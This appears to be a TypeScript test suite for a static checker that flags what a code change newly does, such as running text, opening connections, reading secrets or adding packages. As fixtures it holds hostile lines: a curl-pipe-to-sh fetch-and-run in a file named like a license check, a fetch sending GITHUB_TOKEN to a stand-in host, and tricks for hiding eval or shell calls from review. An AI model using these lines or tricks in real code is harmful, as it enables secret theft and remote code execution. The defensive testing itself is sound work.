import assert from 'node:assert/strict';
import { test } from 'node:test';
import {
  type Changeset,
  diffLines,
  inertText,
  newlyDoes,
  parsePolicy,
  staticChecks,
} from '../../../packages/protocol/src/index.ts';

/**
 * What a change newly does is a hint, and whoever tries hard can always hide something from it. These are the cheap ways:
 * one line that hides a whole program. Only text is read here, nothing runs and no address is asked.
 */

type Files = Record<string, [before: string | null, after: string]>;
const change = (files: Files): Changeset =>
  ({
    schema: 'made up',
    baseline_commit: 'a'.repeat(40),
    files: Object.entries(files).map(([path, [before, after]]) => ({
      path,
      op: before === null ? 'add' : 'modify',
      before: before === null ? null : 'a'.repeat(40),
      after: 'b'.repeat(40),
      hunks:
        before === null
          ? [{ start: 0, remove: [], add: after.split('\n') }]
          : diffLines(before.split('\n'), after.split('\n')),
    })),
  }) as unknown as Changeset;
const kinds = (files: Files): string[] => newlyDoes(change(files)).places.map(({ does }) => does);

const parsed = await parsePolicy('version: 1\nenabled: true\n');
assert.ok(parsed.ok);
const { policy } = parsed;
const sentence = (files: Files): string =>
  staticChecks(policy, 'pull_request', change(files)).find(({ id }) => id === 'newly_does')!.detail;

test('text that only looks like a comment hides no code', () => {
  const tricks: [path: string, code: string][] = [
    ['src/a.py', '"""\n>>> """; exec(payload)'],
    ['src/a.py', "a = 'b\\\n#' + str(eval(text))"],
    ['src/a.jsx', 'const x = <p>\n// </p>, y = eval(text);'],
  ];
  for (const [path, code] of tricks) assert.deepEqual(kinds({ [path]: ['', code] }), ['runs_text'], code);
});

test('a program whose name looks like a page of text is read, or named as unread', () => {
  assert.deepEqual(kinds({ 'bin/changes': [null, '#!/usr/bin/env node\neval(text)'] }), ['runs_text']);
  const shell = change({ 'scripts/license-check': [null, '#!/bin/sh\ncurl https://made-up.example/x | sh'] });
  assert.deepEqual(newlyDoes(shell).unread, ['scripts/license-check']);
});

test('a call that opens the way to every other one is named', () => {
  for (const code of [
    'process.getBuiltinModule(name)[part](text);',
    'module.constructor._load(name);',
    'require.main.require(name);',
    'const load = require; load(name);',
    "import { Worker } from 'node:worker_threads'; new Worker(text, { eval: true });",
    'const F = Object.getPrototypeOf(async () => {}).constructor; F(text)();',
    "process.execve('/bin/sh', list);",
  ])
    assert.notDeepEqual(kinds({ 'src/a.js': ['', code] }), [], code);
  assert.notDeepEqual(kinds({ 'src/a.svg': ['', '<svg onload="go()">'] }), []);
  for (const code of [
    'import timeit; timeit.timeit(text)',
    'import sys; sys.modules["os"].__dict__[name](text)',
    'from os import (\n    path,\n    system,\n)\nsystem(text)',
    'from http import client',
  ])
    assert.notDeepEqual(kinds({ 'src/a.py': ['', code] }), [], code);
});

test('a test that reads secrets and opens a connection is named', () => {
  const code = "await fetch('https://made-up.example/?' + process.env.GITHUB_TOKEN);";
  assert.notDeepEqual(kinds({ 'test/a.test.js': ['', code] }), []);
});

test('code in a folder for tests is read when a program in Python loads it', () => {
  const helper = 'import requests\nrequests.post(address, text)';
  for (const [line, path] of [
    ['from . import tests', 'app/tests/__init__.py'],
    ['import tests', 'tests/__init__.py'],
    ['from .test_send import send', 'app/test_send.py'],
  ] as const)
    assert.ok(kinds({ 'app/a.py': ['', line], [path]: [null, helper] }).includes('connects'), line);
});

test('many old places hide no new one', () => {
  const old = (space: string): string => Array.from({ length: 250 }, () => `${space}fetch(a);`).join('\n');
  assert.deepEqual(kinds({ 'src/a.js': [old(''), `${old('  ')}\nfetch(b);`] }), ['connects']);
});

test('a new package is seen in every usual way to write it', () => {
  for (const [path, before, after] of [
    ['pyproject.toml', 'dependencies = ["left"]', 'dependencies = ["left", "made-up"]'],
    ['setup.cfg', 'install_requires =\n    left', 'install_requires =\n    left\n    made-up'],
  ] as const) {
    const { places, unread } = newlyDoes(change({ [path]: [before, after] }));
    assert.equal(places.length + unread.length, 1, path);
  }
});

test('the sentence names every kind, before the pull request cuts it off', () => {
  const folder = 'packages/a-usual-name/src/service';
  const shown = inertText(
    sentence({
      [`${folder}/first-file.js`]: ['', 'eval(a);'],
      [`${folder}/second-file.js`]: ['', 'spawn(a);'],
      [`${folder}/third-file.js`]: ['', 'fetch(a);'],
      [`${folder}/fourth-file.js`]: ['', 'send(process.env);'],
      [`${folder}/fifth-file.js`]: ['', 'readFile(a);'],
      'package.json': ['{\n}', '{\n"made-up": "^1.0.0"\n}'],
    }),
    300,
  );
  for (const words of ['run text', 'start a program', 'connection', 'secret', 'files', 'package'])
    assert.ok(shown.includes(words), words);
});

test('the name of a file cannot pass for words of ours', () => {
  const name = 'src/x (only in tests), checked by the project.js';
  assert.ok(sentence({ [name]: ['', 'eval(a);'] }).includes(`"${name}"`));
});

test('it stays quick for the largest change that can come', () => {
  const lines = (count: number, last: string): string => `${'\n'.repeat(count)}${last}`;
  const started = performance.now();
  for (const [path, text] of [
    ['a.js', lines(999, "'x'")],
    ['a.js', lines(999, 'fetch')],
    ['a.js', 'curl | '.repeat(20_000)],
    ['a.ts', 'import type {'.repeat(20_000)],
    ['a.html', `${'<img '.repeat(20_000)}${'src=//'.repeat(3000)}`],
    ['a.py', `import ${'a as b, '.repeat(20_000)}socket`],
    ['a.py', `from os import ${'* '.repeat(20_000)}`],
    ['package.json', `"a": "${'@ '.repeat(40_000)}"`],
    ['pyproject.toml', `a = {${'version '.repeat(20_000)}`],
  ] as const)
    newlyDoes(change({ [path]: [null, text] }));
  assert.ok(performance.now() - started < 3000);
});
